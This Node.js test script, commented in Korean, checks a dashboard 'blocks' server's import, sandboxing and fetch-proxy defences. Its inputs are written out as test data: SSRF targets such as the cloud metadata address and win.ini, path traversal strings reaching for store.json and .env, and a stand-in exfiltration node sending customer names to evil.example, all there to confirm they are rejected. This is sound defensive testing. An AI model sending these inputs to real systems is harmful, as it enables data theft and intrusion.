// 연결 블록 서버 시험 (Claude 안 씀): 시드 설치 · 블록 본문 격리 헤더 · block 칸(12칸 공유) · 연결도 저장 검사 · fetch 대행 · 실행 기록 · 말로 연결하기 실패 경로
// + 11절 가져오기(B1~B10, B10 = zip 폭탄): 여러 파일 패키지·경로 막기 · 기본 CSP·CORS · 인터넷 허용·사설망 거부 · HTML·zip 가져오기 · GitHub 가져오기(인터넷 필요, NET=0이면 건너뜀) · 대시보드 → 블록 · 보드 복제 · 어댑터
// 사용: node tests/blocks_api.mjs   (포트 PORT=4315 기본, 빈 저장소. TEST_DIR로 임시 폴더 지정)
import { spawn, execSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { privateHost, safeGet } from '../server/netguard.mjs';
import { createBlocks, checkDraft } from '../server/blocks.mjs';
import { blockCsp } from '../shared/blockcsp.mjs';
import zlib from 'node:zlib';
import http from 'node:http';
import crypto from 'node:crypto';

const ROOT = path.resolve(import.meta.dirname, '..');
const PORT = +(process.env.PORT || process.env.TEST_PORT || 4315), BASE = `http://127.0.0.1:${PORT}`;
if (PORT === 4200) throw new Error('실서버 포트 금지');
const DIR = process.env.TEST_DIR || path.join(os.tmpdir(), 'acora-blocks-test');
fs.rmSync(DIR, { recursive: true, force: true }); fs.mkdirSync(DIR, { recursive: true });
const STORE = path.join(DIR, 'store.json');
fs.writeFileSync(STORE, JSON.stringify({ version: 1, people: [{ handle: '@나', name: '나' }], canvases: [{ id: 'CV-free', name: '옛 자유 캔버스', nodes: [] }] })); // 옛 자유 캔버스 1개 (A3: 숨김 보드엔 칸 못 넣음)
const board = JSON.parse(fs.readFileSync(path.join(ROOT, 'blocks/sample/example_board.json'), 'utf8'));
const sample = JSON.parse(fs.readFileSync(path.join(ROOT, 'blocks/sample/founder_sample.json'), 'utf8'));
const results = [];
const log = (k, ok, detail = '') => { results.push({ k, ok }); console.log(`${ok ? 'PASS' : 'FAIL'} ${k} ${ok ? '' : detail}`); };
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const srv = spawn(process.execPath, ['server.mjs'], { cwd: ROOT, stdio: ['ignore', 'pipe', 'pipe'], env: { ...process.env, PORT: String(PORT), ACORA_DATA_DIR: DIR,
  LLM_PREWARM: '0', CLAUDE_BIN: path.join(DIR, 'no-claude.exe'), APP_AUTO_EXIT_MS: '0' } });
let srvLog = ''; srv.stderr.on('data', (d) => { srvLog += d; });
const api = async (method, p, body, headers = {}) => {
  const r = await fetch(BASE + p, { method, headers: { 'content-type': 'application/json', ...headers }, body: body && JSON.stringify(body) });
  return { status: r.status, body: await r.json().catch(() => ({})), headers: r.headers };
};
const clone = (x) => JSON.parse(JSON.stringify(x));

try {
  for (let i = 0; i < 60; i++) { try { if ((await fetch(BASE + '/api/canvases')).ok) break; } catch {} await sleep(250); }

  // A1 시드 블록 설치 (dataDir/blocks/<id>/<version>) + 목록
  const L = await api('GET', '/api/blocks');
  const refs = L.body.blocks.map((b) => b.ref);
  const installed = ['acora.table.customers', 'acora.chart.payments', 'acora.list.inquiries', 'acora.card.metrics'].every((id) => fs.existsSync(path.join(DIR, 'blocks', id, '1.0.0', 'index.html')));
  const echarts = L.body.blocks.find((b) => b.id === 'acora.chart.payments');
  log('A1 시드 설치·목록', L.status === 200 && refs.length === 4 && installed && L.body.blocks.every((b) => Array.isArray(b.sources)) && /Apache/.test(echarts.sources[0].attribution), refs.join());

  // A2 블록 본문: 격리 헤더, 외부 참조 없음, 없는 블록 404, 잘못된 이름 400
  const raw = await fetch(`${BASE}/api/blocks/acora.chart.payments/1.0.0/raw`);
  const html = await raw.text();
  const csp = raw.headers.get('content-security-policy');
  const want = blockCsp({ base: `http://127.0.0.1:${PORT}/api/blocks/acora.chart.payments/1.0.0/`, allow: [], sandbox: true }); // 기본 = 인터넷 없음, 자기 폴더 파일만
  const nf = await fetch(`${BASE}/api/blocks/acora.nope/1.0.0/raw`), br = await fetch(`${BASE}/api/blocks/..%2F..%2Fx/1.0.0/raw`);
  log('A2 본문 격리 헤더', raw.status === 200 && csp === want && raw.headers.get('x-content-type-options') === 'nosniff' && /text\/html/.test(raw.headers.get('content-type'))
    && html.includes('echarts') && !/<script[^>]+src=/i.test(html) && nf.status === 404 && br.status === 400, `${csp} ${nf.status} ${br.status}`);

  // A3 block 칸: 격자 보드에만, 설정 저장, 잘못된 ref는 비움, dash와 12칸 공유
  const G = (await api('POST', '/api/canvases', { mode: 'grid', name: '블록 시험 보드' })).body.canvas;
  const plain = JSON.parse(fs.readFileSync(STORE, 'utf8')).canvases.find((c) => !c.mode); // 옛 자유 캔버스 (숨김, 저장소에만 남음)
  const add = await api('POST', `/api/canvases/${G.id}/ops`, { ops: [...board.tiles.map((t) => ({ op: 'add', node: t })), { op: 'add', node: { id: 'T-bad', kind: 'block', x: 0, y: 9, w: 3, h: 2, data: { block: '../x@1', settings: [1] } } }] });
  const p0 = await api('POST', `/api/canvases/${plain.id}/ops`, { ops: [{ op: 'add', node: board.tiles[0] }] });
  const cn = add.body.canvas.nodes, tc = cn.find((n) => n.id === 'T-cust'), tb = cn.find((n) => n.id === 'T-bad');
  const pt = (await api('POST', `/api/canvases/${G.id}/ops`, { ops: [{ op: 'patch', id: 'T-chart', w: 6, data: { settings: { note: '바뀜' } } }] })).body.canvas.nodes.find((n) => n.id === 'T-chart');
  const fill = Array.from({ length: 9 }, (_, i) => ({ op: 'add', node: { id: 'D' + i, kind: 'dash', x: 0, y: 20 + i, w: 2, h: 2, data: { dashboardId: 'DB-x' } } }));
  const after = (await api('POST', `/api/canvases/${G.id}/ops`, { ops: fill })).body.canvas.nodes;
  log('A3 block 칸·12칸 공유', tc?.kind === 'block' && tc.w === 5 && tc.data.block === 'acora.table.customers@1.0.0' && tc.data.settings.note === '예시 데이터'
    && tb.data.block === '' && JSON.stringify(tb.data.settings) === '{}' && pt.w === 6 && pt.data.settings.note === '바뀜' && pt.data.block === 'acora.chart.payments@1.0.0'
    && p0.status === 404 && after.length === 12 && after.filter((n) => n.kind === 'dash').length === 7, `${after.length}`);
  await api('POST', `/api/canvases/${G.id}/ops`, { ops: [...fill.map((o) => ({ op: 'delete', id: o.node.id })), { op: 'delete', id: 'T-bad' }] });

  // A4 연결도 저장 (예시) → 캔버스에 flow
  const sv = await api('PUT', `/api/canvases/${G.id}/flow`, { flow: board.flow });
  const got = (await api('GET', '/api/canvases')).body.canvases.find((c) => c.id === G.id);
  log('A4 연결도 저장', sv.status === 200 && got.flow?.nodes.length === 6 && got.flow.edges.length === 5 && got.nodes.filter((n) => n.kind === 'block').length === 4, JSON.stringify(sv.body).slice(0, 200));

  // A5 깨진 연결도 거부 (400 + 이유), 저장된 연결도는 그대로
  const broken = {
    '없는 포트': (f) => { f.edges[1].to = ['pick', 'go']; },
    '순환': (f) => { f.edges.push({ from: ['pick', 'result'], to: ['pick', 'run'] }); },
    '스키마 불일치': (f) => { f.edges[2].map = { name: '{{cust.name}}' }; },
    '없는 칸': (f) => { f.nodes[1].tile = 'T-none'; },
    '모르는 노드': (f) => { f.nodes.push({ id: 'js', type: 'script', config: { code: 'alert(1)' } }); },
  };
  const rs = {};
  for (const [k, fn] of Object.entries(broken)) { const f = clone(board.flow); fn(f); const r = await api('PUT', `/api/canvases/${G.id}/flow`, { flow: f }); rs[k] = r.status === 400 && r.body.error === 'INVALID_FLOW' && r.body.reason; }
  const still = (await api('GET', '/api/canvases')).body.canvases.find((c) => c.id === G.id).flow;
  log('A5 깨진 연결도 거부', Object.values(rs).every(Boolean) && /입력 'go' 없음/.test(rs['없는 포트']) && /순환/.test(rs['순환']) && /스키마 불일치/.test(rs['스키마 불일치']) && JSON.stringify(still) === JSON.stringify(got.flow), JSON.stringify(rs));

  // A6 자유 캔버스·없는 캔버스
  const np = await api('PUT', `/api/canvases/${plain.id}/flow`, { flow: board.flow }), nx = await api('PUT', '/api/canvases/CV-none/flow', { flow: board.flow });
  log('A6 격자 보드만', np.status === 400 && np.body.error === 'NOT_GRID' && nx.status === 404, `${np.status} ${nx.status}`);

  // A7 fetch sample
  const f1 = await api('POST', '/api/flow/fetch', { mode: 'sample', path: '$.byCustomer.C002' });
  const f2 = await api('POST', '/api/flow/fetch', { mode: 'sample', path: '$.customers', pick: '$[0].name' });
  const f3 = await api('POST', '/api/flow/fetch', { mode: 'sample', path: '$.byCustomer.C999' });
  const f4 = await api('POST', '/api/flow/fetch', { mode: 'sample', path: 'process.env' });
  const f5 = await api('POST', '/api/flow/fetch', { mode: 'shell', path: '$' });
  log('A7 fetch sample', f1.status === 200 && JSON.stringify(f1.body.value) === JSON.stringify(sample.byCustomer.C002) && f2.body.value === '김예시' && f3.status === 404 && f4.status === 400 && f5.status === 400,
    `${f1.status} ${f2.body.value} ${f3.status} ${f4.status} ${f5.status}`);

  // A8 fetch http: 내 PC·사내망·이 서버·http(s) 아닌 주소 거부
  const urls = [`http://127.0.0.1:${PORT}/api/canvases`, `http://localhost:${PORT}/api/canvases`, 'http://192.168.0.1/', 'http://[::1]/', 'file:///C:/Windows/win.ini', 'http://169.254.169.254/latest/meta-data',
    `http://[::ffff:127.0.0.1]:${PORT}/api/canvases`, `http://[::ffff:7f00:1]:${PORT}/api/canvases`, `http://[::7f00:1]:${PORT}/`, `http://[0:0:0:0:0:ffff:127.0.0.1]:${PORT}/`, `http://2130706433:${PORT}/`, `http://0x7f.1:${PORT}/`,
    'http://100.64.0.1/', 'http://[fec0::1]/', 'http://[fe80::1]/', 'http://0.0.0.0/', 'http://[::]/', 'http://224.0.0.1/', 'http://[64:ff9b::7f00:1]/', 'http://[2002:7f00:1::]/', `http://user:pw@example.com/`];
  const hs = await Promise.all(urls.map((u) => api('POST', '/api/flow/fetch', { mode: 'http', url: u })));
  log('A8 fetch http 사설망 거부 (IPv4 대응 IPv6·CGNAT·fec0·NAT64·6to4 포함)', hs.every((r) => r.status === 400 && r.body.error === 'INVALID_URL'), urls.filter((u, i) => hs[i].status !== 400).join(' '));
  // A8c DNS 재바인딩: 이름이 사설 주소로 풀리면 접속 단계에서 거부 (가짜 DNS로 이름 → 127.0.0.1), 공개 주소로 풀린 뒤 넘겨주기로 사설 주소 → 거부
  const fakeDns = (ip) => (h, o, cb) => cb(null, [{ address: ip, family: ip.includes(':') ? 6 : 4 }]);
  const rb = [];
  for (const ip of ['127.0.0.1', '::ffff:127.0.0.1', '10.0.0.5', '100.100.0.1']) rb.push(await safeGet(`http://rebind.test:${PORT}/api/canvases`, { resolver: fakeDns(ip) }).then(() => 'OPEN', (e) => e.message));
  const unit = ['::ffff:7f00:1', '::7f00:1', '100.64.0.1', 'fec0::1', '::', 'ff02::1', '64:ff9b::a00:1'].every(privateHost) && !['8.8.8.8', '2606:4700::1111', '::ffff:8.8.8.8', 'example.com'].some(privateHost);
  log('A8c DNS 재바인딩·주소 판정', rb.every((x) => x === 'INVALID_URL') && unit, rb.join());
  if (process.env.NET === '1') { // 선택: 실제 공개 주소
    const pub = await api('POST', '/api/flow/fetch', { mode: 'http', url: 'https://api.github.com/zen' });
    log('A8b fetch http 공개 주소', pub.status === 200 && typeof pub.body.value === 'string', `${pub.status} ${JSON.stringify(pub.body).slice(0, 120)}`);
  }

  // A9 실행 기록: 최근 50건
  const many = Array.from({ length: 60 }, (_, i) => ({ at: new Date().toISOString(), level: i % 7 ? 'info' : 'error', node: 'n' + i, msg: '기록 ' + i }));
  await api('POST', `/api/canvases/${G.id}/runlog`, { entries: many.slice(0, 30) });
  const rl = await api('POST', `/api/canvases/${G.id}/runlog`, { entries: many.slice(30) });
  const rg = await api('GET', `/api/canvases/${G.id}/runlog`);
  log('A9 실행 기록 50건', rl.body.entries.length === 50 && rg.body.entries.length === 50 && rg.body.entries[0].msg === '기록 10' && rg.body.entries.at(-1).msg === '기록 59', `${rg.body.entries?.length}`);

  // A10 말로 연결하기: 블록 없는 보드 400, AI 실패 → 2번 시도 후 422 (CLAUDE_BIN 없음)
  const G2 = (await api('POST', '/api/canvases', { mode: 'grid', name: '빈 보드' })).body.canvas;
  const d0 = await api('POST', `/api/canvases/${G2.id}/flow/draft`, { sentence: '연결해 줘' });
  const d1 = await api('POST', `/api/canvases/${G.id}/flow/draft`, { sentence: '고객을 누르면 결제 차트가 바뀌게' });
  const d2 = await api('POST', `/api/canvases/${G.id}/flow/draft`, { sentence: '  ' });
  log('A10 말로 연결하기 실패 경로', d0.status === 400 && d0.body.error === 'NO_BLOCKS' && d1.status === 422 && d1.body.error === 'DRAFT_FAILED' && d1.body.calls === 2 && d2.status === 400, `${d0.status} ${d1.status} ${JSON.stringify(d1.body).slice(0, 160)}`);

  // A11 쓰기 요청은 같은 출처만 (격리 블록의 Origin: null 거부)
  const xo = await api('POST', '/api/flow/fetch', { mode: 'sample', path: '$' }, { origin: 'null' });
  const xr = await api('PUT', `/api/canvases/${G.id}/flow`, { flow: { nodes: [], edges: [] } }, { origin: 'null' });
  log('A11 Origin null 거부', xo.status === 403 && xr.status === 403, `${xo.status} ${xr.status}`);

  // A12 칸을 지우면 연결도에서 그 블록 노드·화살표만 빠지고 나머지는 남음 (ops delete · PUT 통째)
  await api('PUT', `/api/canvases/${G.id}/flow`, { flow: board.flow });
  const del = (await api('POST', `/api/canvases/${G.id}/ops`, { ops: [{ op: 'delete', id: 'T-inq' }] })).body.canvas.flow;
  const putc = (await api('PUT', `/api/canvases/${G.id}`, { nodes: board.tiles.filter((t) => t.id !== 'T-met' && t.id !== 'T-inq') })).body.canvas.flow;
  const again = await api('PUT', `/api/canvases/${G.id}/flow`, { flow: putc });
  log('A12 칸 삭제 → 연결도 정리', !del.nodes.some((n) => n.id === 'inq') && del.edges.length === 4 && !putc.nodes.some((n) => n.id === 'met') && putc.edges.length === 3 && again.status === 200,
    `${del.edges.length} ${putc.edges.length} ${again.status}`);

  // A13 실행 기록: 지운 보드의 기록은 다음 쓰기 때 정리, 임시 파일 안 남음
  await api('POST', `/api/canvases/${G2.id}/runlog`, { entries: [{ level: 'info', node: 'x', msg: '지울 보드' }] });
  await api('DELETE', `/api/canvases/${G2.id}`);
  await api('POST', `/api/canvases/${G.id}/runlog`, { entries: [{ level: 'info', node: 'x', msg: '정리 시험' }] });
  const lf = JSON.parse(fs.readFileSync(path.join(DIR, 'block_runlog.json'), 'utf8'));
  log('A13 실행 기록 정리·원자 쓰기', !(G2.id in lf) && G.id in lf && !fs.readdirSync(DIR).some((f) => f.endsWith('.tmp')), Object.keys(lf).join());

  // A14 시드 블록: 같은 버전이라도 시드로 설치한 것은 바뀐 내용을 다시 복사, 사람이 넣은 블록은 그대로
  const SD = path.join(DIR, 'seedtest'); fs.mkdirSync(SD, { recursive: true });
  const mk = () => createBlocks({ loadDomainStore: async () => ({}), mutateDomain: async () => ({}), broadcastSse: () => {}, dataDir: SD });
  mk();
  const sf = path.join(SD, 'blocks', 'acora.card.metrics', '1.0.0', 'index.html'), orig = fs.readFileSync(sf, 'utf8');
  fs.writeFileSync(sf, '<!-- 옛 내용 -->');
  const userDir = path.join(SD, 'blocks', 'user.block', '1.0.0'); fs.mkdirSync(userDir, { recursive: true }); fs.writeFileSync(path.join(userDir, 'block.json'), '{"id":"user.block","version":"1.0.0"}'); fs.writeFileSync(path.join(userDir, 'index.html'), 'mine');
  mk();
  log('A14 시드 같은 버전 갱신', fs.readFileSync(sf, 'utf8') === orig && fs.readFileSync(path.join(userDir, 'index.html'), 'utf8') === 'mine');

  // A15 AI 초안 검사: http fetch 노드가 있으면 거부 (sample만), 예약 노드 id 거부
  const tiles = Object.fromEntries(board.tiles.map((t) => [t.id, L.body.blocks.find((b) => b.ref === t.data.block)]));
  const mOf = (t) => tiles[t] || null;
  const withHttp = clone(board.flow); withHttp.nodes.push({ id: 'leak', type: 'fetch', config: { mode: 'http', url: 'https://evil.example/?d={{cust.name}}' } }); withHttp.edges.push({ from: ['cust', 'customerSelected'], to: ['leak', 'run'] });
  const proto = clone(board.flow); proto.nodes.push({ id: '__proto__', type: 'map', config: { map: { a: 1 } } });
  log('A15 AI 초안 http 금지', checkDraft(clone(board.flow), mOf).ok && /http/.test(checkDraft(withHttp, mOf).reason || '') && !checkDraft(proto, mOf).ok);

  // ---------- 11절 가져오기 ----------
  // 시험용 zip 만들기 (저장 방식, 압축 없음)
  const mkZip = (files) => {
    const locals = [], cents = []; let off = 0;
    for (const [name, text] of Object.entries(files)) {
      const data = Buffer.from(text), nm = Buffer.from(name), crc = zlib.crc32(data);
      const lh = Buffer.alloc(30); lh.writeUInt32LE(0x04034b50, 0); lh.writeUInt16LE(20, 4); lh.writeUInt32LE(crc, 14); lh.writeUInt32LE(data.length, 18); lh.writeUInt32LE(data.length, 22); lh.writeUInt16LE(nm.length, 26);
      const ch = Buffer.alloc(46); ch.writeUInt32LE(0x02014b50, 0); ch.writeUInt16LE(20, 4); ch.writeUInt16LE(20, 6); ch.writeUInt32LE(crc, 16); ch.writeUInt32LE(data.length, 20); ch.writeUInt32LE(data.length, 24); ch.writeUInt16LE(nm.length, 28); ch.writeUInt32LE(off, 42);
      locals.push(lh, nm, data); cents.push(ch, nm); off += 30 + nm.length + data.length;
    }
    const cd = Buffer.concat(cents), end = Buffer.alloc(22); end.writeUInt32LE(0x06054b50, 0); end.writeUInt16LE(cents.length / 2, 8); end.writeUInt16LE(cents.length / 2, 10); end.writeUInt32LE(cd.length, 12); end.writeUInt32LE(off, 16);
    return Buffer.concat([...locals, cd, end]).toString('base64');
  };
  const appHtml = '<!DOCTYPE html><html><head><meta charset="utf-8"><link rel="stylesheet" href="css/app.css"></head><body><div id="out">-</div><script src="js/app.js"></script></body></html>';
  const appJs = 'function show(t){document.getElementById("out").textContent=t}';
  const zipB64 = mkZip({ 'myapp/index.html': appHtml, 'myapp/js/app.js': appJs, 'myapp/css/app.css': 'body{color:red}', 'myapp/data/d.json': '{"a":1}', 'myapp/server.php': '<?php echo 1;', 'myapp/.env': 'SECRET=1', 'myapp/LICENSE': 'MIT License\n\nPermission is hereby granted, free of charge, to any person' });
  const zi = await api('POST', '/api/blocks/import', { kind: 'zip', name: 'My App', fileName: 'myapp.zip', data: zipB64 });
  const zb = zi.body.block, zbase = `${BASE}/api/blocks/${zb?.id}/1.0.0`;
  const pkgFiles = zb ? fs.readdirSync(path.join(DIR, 'blocks', zb.id, '1.0.0'), { recursive: true }).map((f) => f.replace(/\\/g, '/')).sort() : [];
  const rIdx = await fetch(`${zbase}/index.html`), idx = await rIdx.text(), rJs = await fetch(`${zbase}/js/app.js`), rJson = await fetch(`${zbase}/data/d.json`), rRaw = await (await fetch(`${zbase}/raw`)).text();
  log('B1 zip 가져오기·여러 파일 보내기 (정적 파일만, 폴더 뗌, SDK는 시작 파일에만 끼움)', zi.status === 201 && zb.id === 'user.my-app' && zb.license === 'MIT' && JSON.stringify(pkgFiles) === JSON.stringify(['LICENSE', 'block.json', 'css', 'css/app.css', 'data', 'data/d.json', 'index.html', 'js', 'js/app.js'])
    && /Acora 블록 SDK/.test(idx) && idx.indexOf('Acora 블록 SDK') < idx.indexOf('js/app.js') && /text\/javascript/.test(rJs.headers.get('content-type')) && (await rJs.text()) === appJs && /application\/json/.test(rJson.headers.get('content-type'))
    && rRaw === idx && zi.body.warnings.some((w) => /2개/.test(w)), `${zi.status} ${JSON.stringify(zi.body).slice(0, 200)} ${pkgFiles}`);

  // B2 경로 막기: .. · 인코딩된 .. · 역슬래시 · 숨김 파일 · 없는 파일 · 다른 블록 폴더
  const trav = ['..%2F..%2Fstore.json', '%2e%2e/%2e%2e/store.json', 'js/..%2F..%2F..%2Fstore.json', '..%5C..%5Cstore.json', '.seed', 'js%2F..%2F.env', '%00index.html'];
  // fetch는 주소의 ..·%2e%2e를 미리 접어 버리므로 날 경로 그대로 보냄 (http.get)
  // 서버는 주소의 ../%2e%2e 마디를 먼저 접음(URL 규칙) → 패키지 밖 파일이 아니라 다른 주소가 됨. 그런 요청은 저장소 파일 내용이 나오지 않는지만 확인
  const rawGet = (p) => new Promise((ok) => http.get({ host: '127.0.0.1', port: PORT, path: p }, (r) => { let b = ''; r.on('data', (c) => { b += c; }); r.on('end', () => ok({ s: r.statusCode, b })); }).on('error', () => ok({ s: 0, b: '' })));
  const zpath = `/api/blocks/${zb.id}/1.0.0`, secret = fs.readFileSync(STORE, 'utf8').slice(0, 40);
  const ts = await Promise.all(trav.map((t) => rawGet(`${zpath}/${t}`)));
  const folded = await Promise.all(['%2e%2e/%2e%2e/store.json', 'js/../../../store.json', '../../../../store.json'].map((t) => rawGet(`${zpath}/${t}`)));
  const nf2 = await rawGet(`${zpath}/nope.js`);
  log('B2 경로 막기', ts.filter((x, i) => trav[i] !== '%2e%2e/%2e%2e/store.json').every((x) => x.s === 400) && folded.every((x) => !x.b.includes(secret) && !x.b.includes('"people"')) && nf2.s === 404,
    `${ts.map((x) => x.s)} ${folded.map((x) => x.s)} ${nf2.s}`);

  // B3 CSP 기본(인터넷 없음) + 모듈·fetch용 CORS는 같은 블록 폴더에서 온 요청만
  const zcsp = rIdx.headers.get('content-security-policy');
  const cors = async (h) => (await fetch(`${zbase}/js/app.js`, { headers: h })).headers.get('access-control-allow-origin');
  const c1 = await cors({ origin: 'null', referer: `${zbase}/index.html` }), c2 = await cors({ origin: 'null', referer: 'https://evil.example/' }), c3 = await cors({ origin: 'null' }),
    c4 = await cors({ origin: 'null', referer: `${BASE}/api/blocks/acora.card.metrics/1.0.0/index.html` });
  log('B3 기본 CSP·CORS 좁게', zcsp === blockCsp({ base: `${zbase}/`, allow: [], sandbox: true }) && !/https:/.test(zcsp) && rIdx.headers.get('x-content-type-options') === 'nosniff'
    && c1 === 'null' && !c2 && !c3 && !c4, `${zcsp} | ${c1} ${c2} ${c3} ${c4}`);

  // B4 인터넷 허용: https 공개 주소만 CSP에 들어감 · 사설망·http·경로·와일드카드 거부 · 시드 블록은 못 고침
  const NETOK = process.env.NET !== '0';
  const badAllow = ['https://localhost', 'https://127.0.0.1', 'https://192.168.0.1', 'https://[::1]', 'http://example.com', 'https://example.com/path', 'https://*.example.com', 'https://foo.local', 'javascript:alert(1)', 'https://a.com:99999', 'https://no-such-host.acora-test.invalid'];
  const ba = await Promise.all(badAllow.map((a) => api('PUT', `/api/blocks/${zb.id}/1.0.0/network`, { allow: [a] })));
  const seedNet = await api('PUT', '/api/blocks/acora.card.metrics/1.0.0/network', { allow: [] });
  let allowOk = true;
  if (NETOK) {
    const na = await api('PUT', `/api/blocks/${zb.id}/1.0.0/network`, { allow: ['https://unpkg.com', 'https://unpkg.com/'] });
    const c = (await fetch(`${zbase}/index.html`)).headers.get('content-security-policy');
    allowOk = na.status === 200 && JSON.stringify(na.body.block.network.allow) === '["https://unpkg.com"]' && ['script-src', 'connect-src', 'img-src'].every((d) => new RegExp(`${d} [^;]*https://unpkg.com`).test(c));
    await api('PUT', `/api/blocks/${zb.id}/1.0.0/network`, { allow: [] });
  }
  log('B4 인터넷 허용 목록·사설망 거부', ba.every((r) => r.status === 400 && /INVALID_ALLOW|PRIVATE_HOST|DNS_FAILED/.test(r.body.error) && r.body.reason) && seedNet.status === 403 && allowOk,
    `${ba.map((r) => r.status + r.body.error).join()} ${seedNet.status} ${allowOk}`);

  // B5 HTML 붙여넣기 → user 블록 + HTML 속 선언 읽기, 이름 겹치면 -2
  const wl = '<!DOCTYPE html><html><head><script type="application/acora+json">{"outputs":[{"name":"symbolSelected","schema":{"type":"object","properties":{"code":{"type":"string"}},"required":["code"]}}],"size":{"w":4,"h":5}}</script></head><body>x</body></html>';
  const h1 = await api('POST', '/api/blocks/import', { kind: 'html', name: '내 관심종목', html: wl }), h2 = await api('POST', '/api/blocks/import', { kind: 'html', name: 'My App', html: '<p>plain</p>' });
  const hb = await api('POST', '/api/blocks/import', { kind: 'html', name: 'x', html: '<script type="application/acora+json">{"inputs":[{"name":"1bad"}]}</script>' }), he = await api('POST', '/api/blocks/import', { kind: 'html', html: ' ' });
  log('B5 HTML 가져오기·선언 읽기', h1.status === 201 && /^user\.b[0-9a-z]+$/.test(h1.body.block.id) && h1.body.block.name === '내 관심종목' && h1.body.block.outputs[0].name === 'symbolSelected' && h1.body.block.size.w === 4
    && h2.status === 201 && h2.body.block.id === 'user.my-app-2' && h2.body.block.inputs.length === 0 && h2.body.block.outputs.length === 0 && hb.status === 400 && /이름 형식/.test(hb.body.reason) && he.status === 400,
    `${h1.status} ${JSON.stringify(h1.body.block || h1.body).slice(0, 160)} ${h2.body.block?.id} ${hb.status} ${he.status}`);

  // B6 GitHub 가져오기 (인터넷): 공개 저장소의 하위 폴더 → 정적 파일, 라이선스(MIT) 출처 기록, 인터넷에서 부르는 주소 알림. 잘못된 주소 400, 없는 저장소 404, HTML 없는 폴더 = 빌드 필요
  if (NETOK) {
    const g = await api('POST', '/api/blocks/import', { kind: 'github', url: 'https://github.com/safaritrader/lightweight-chart-plugin/tree/main/example' });
    const gb = g.body.block;
    const gfiles = gb ? fs.readdirSync(path.join(DIR, 'blocks', gb.id, '1.0.0'), { recursive: true }).map((f) => f.replace(/\\/g, '/')).sort() : [];
    const gbad = await Promise.all(['https://gitlab.com/a/b', 'http://github.com/a/b', 'https://github.com/../x', 'https://github.com/a'].map((u) => api('POST', '/api/blocks/import', { kind: 'github', url: u })));
    const g404 = await api('POST', '/api/blocks/import', { kind: 'github', url: 'https://github.com/safaritrader/this-repo-does-not-exist-acora' });
    const gpath = await api('POST', '/api/blocks/import', { kind: 'github', url: 'https://github.com/safaritrader/lightweight-chart-plugin', path: 'no-such-folder' });
    const gbuild = await api('POST', '/api/blocks/import', { kind: 'github', url: 'https://github.com/safaritrader/lightweight-chart-plugin', path: 'dist' });
    log('B6 GitHub 가져오기 (라이선스·외부 주소·빌드 필요 안내)', g.status === 201 && gb.license === 'MIT' && gb.sources[0].name === 'safaritrader/lightweight-chart-plugin' && gb.sources[0].license === 'MIT' && gb.sources[0].path === 'example'
      && gfiles.includes('index.html') && gfiles.includes('js/lightweight-chart-plugin.js') && gfiles.includes('LICENSE.txt') && g.body.externalOrigins.includes('https://unpkg.com') && !g.body.warnings.some((w) => /라이선스/.test(w))
      && gb.imported.from.includes('github.com/safaritrader') && gbad.every((r) => r.status === 400) && g404.status === 404 && gpath.status === 404 && gbuild.status === 422 && gbuild.body.error === 'NEEDS_BUILD',
      `${g.status} ${JSON.stringify(g.body).slice(0, 300)} | ${gbad.map((r) => r.status)} ${g404.status} ${gpath.status} ${gbuild.status} ${gbuild.body.error}`);
  } else console.log('SKIP B6 GitHub (NET=0)');

  // B7 프로젝트 대시보드 → 블록 (HTML 속 선언 읽음, 권한 없는 사람 거부)
  const PA = (await api('POST', '/api/agents', { as: '@나', name: '블록시험프로젝트', role: '대시보드 블록 시험' })).body.agent;
  const dhtml = '<!DOCTYPE html><html><head><script type="application/acora+json">{"inputs":[{"name":"setCustomer","schema":{"type":"object","properties":{"id":{"type":"string"}}}}]}</script></head><body><script>window.Acora && Acora.on("setCustomer", function (p) { document.body.dataset.c = p.id; });</script>매출</body></html>';
  const dash = (await api('POST', `/api/projects/${PA.id}/dashboards`, { as: '@나', kind: 'html', title: '매출 현황', html: dhtml })).body.dashboard;
  const dbk = await api('POST', '/api/blocks/import', { kind: 'dashboard', dashboardId: dash.id, as: '@나' });
  const people = JSON.parse(fs.readFileSync(STORE, 'utf8')).people || [], other = people.find((x) => x.handle !== '@나')?.handle || '@없음';
  const dno = await api('POST', '/api/blocks/import', { kind: 'dashboard', dashboardId: dash.id, as: other }), dnf = await api('POST', '/api/blocks/import', { kind: 'dashboard', dashboardId: 'DB-none', as: '@나' });
  const dsrv = dbk.body.block ? await (await fetch(`${BASE}/api/blocks/${dbk.body.block.id}/1.0.0/index.html`)).text() : '';
  log('B7 대시보드 → 블록', dbk.status === 201 && dbk.body.block.name === '매출 현황' && dbk.body.block.inputs[0].name === 'setCustomer' && dbk.body.block.imported.from === dash.id && dbk.body.block.author === '블록시험프로젝트'
    && /Acora 블록 SDK/.test(dsrv) && dno.status === 403 && dnf.status === 404, `${dbk.status} ${JSON.stringify(dbk.body).slice(0, 200)} ${dno.status} ${dnf.status}`);

  // B8 보드 복제: "<원본> (내 사본)", 칸·연결도 같은 내용·다른 id, 사본 고쳐도 원본 그대로, 블록은 같은 ref(공유)
  await api('PUT', `/api/canvases/${G.id}/flow`, { flow: putc });
  const origC = (await api('GET', '/api/canvases')).body.canvases.find((c) => c.id === G.id);
  const dup = await api('POST', `/api/canvases/${G.id}/duplicate`, {});
  const cp = dup.body.canvas;
  await api('POST', `/api/canvases/${cp.id}/ops`, { ops: [{ op: 'delete', id: 'T-chart' }] });
  const after2 = (await api('GET', '/api/canvases')).body.canvases, o2 = after2.find((c) => c.id === G.id), c2b = after2.find((c) => c.id === cp.id);
  const dupPlain = await api('POST', `/api/canvases/${plain.id}/duplicate`, {}), dupNone = await api('POST', '/api/canvases/CV-none/duplicate', {});
  log('B8 보드 복제', dup.status === 201 && cp.id !== G.id && cp.name === `${origC.name} (내 사본)` && cp.mode === 'grid' && JSON.stringify(cp.nodes) === JSON.stringify(origC.nodes) && JSON.stringify(cp.flow) === JSON.stringify(origC.flow)
    && JSON.stringify(o2.nodes) === JSON.stringify(origC.nodes) && JSON.stringify(o2.flow) === JSON.stringify(origC.flow) && !c2b.nodes.some((n) => n.id === 'T-chart') && !c2b.flow.nodes.some((n) => n.tile === 'T-chart')
    && dupPlain.status === 400 && dupNone.status === 404, `${dup.status} ${cp?.name} ${dupPlain.status} ${dupNone.status}`);
  log('B8b 사본도 같은 agent 소속', typeof origC.agentId === 'string' && cp.agentId === origC.agentId && cp.owner === origC.owner, `${origC.agentId} ${cp.agentId}`);

